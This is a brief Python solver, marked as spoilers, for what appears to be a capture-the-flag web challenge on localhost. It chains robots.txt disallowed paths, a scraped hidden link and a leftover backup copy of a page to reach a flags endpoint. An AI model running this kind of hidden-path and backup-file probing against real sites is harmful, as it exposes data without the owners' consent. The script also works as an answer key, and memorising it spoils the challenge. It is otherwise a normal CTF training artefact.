"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

BASE = sys.argv[1]
hidden = re.findall(r"Disallow: (\S+)", requests.get(BASE + "/robots.txt", timeout=10).text)[-1]
rota = BASE + re.search(r'href="(/green-room/[^"]+)"', requests.get(BASE + hidden, timeout=10).text)[1]
copy = re.search(r"rota\.html\.\w+", requests.get(rota, timeout=10).text)[0]
requests.get(rota.replace("rota.html", copy), timeout=10)
print(requests.get(BASE + "/api/flags", timeout=10).text)
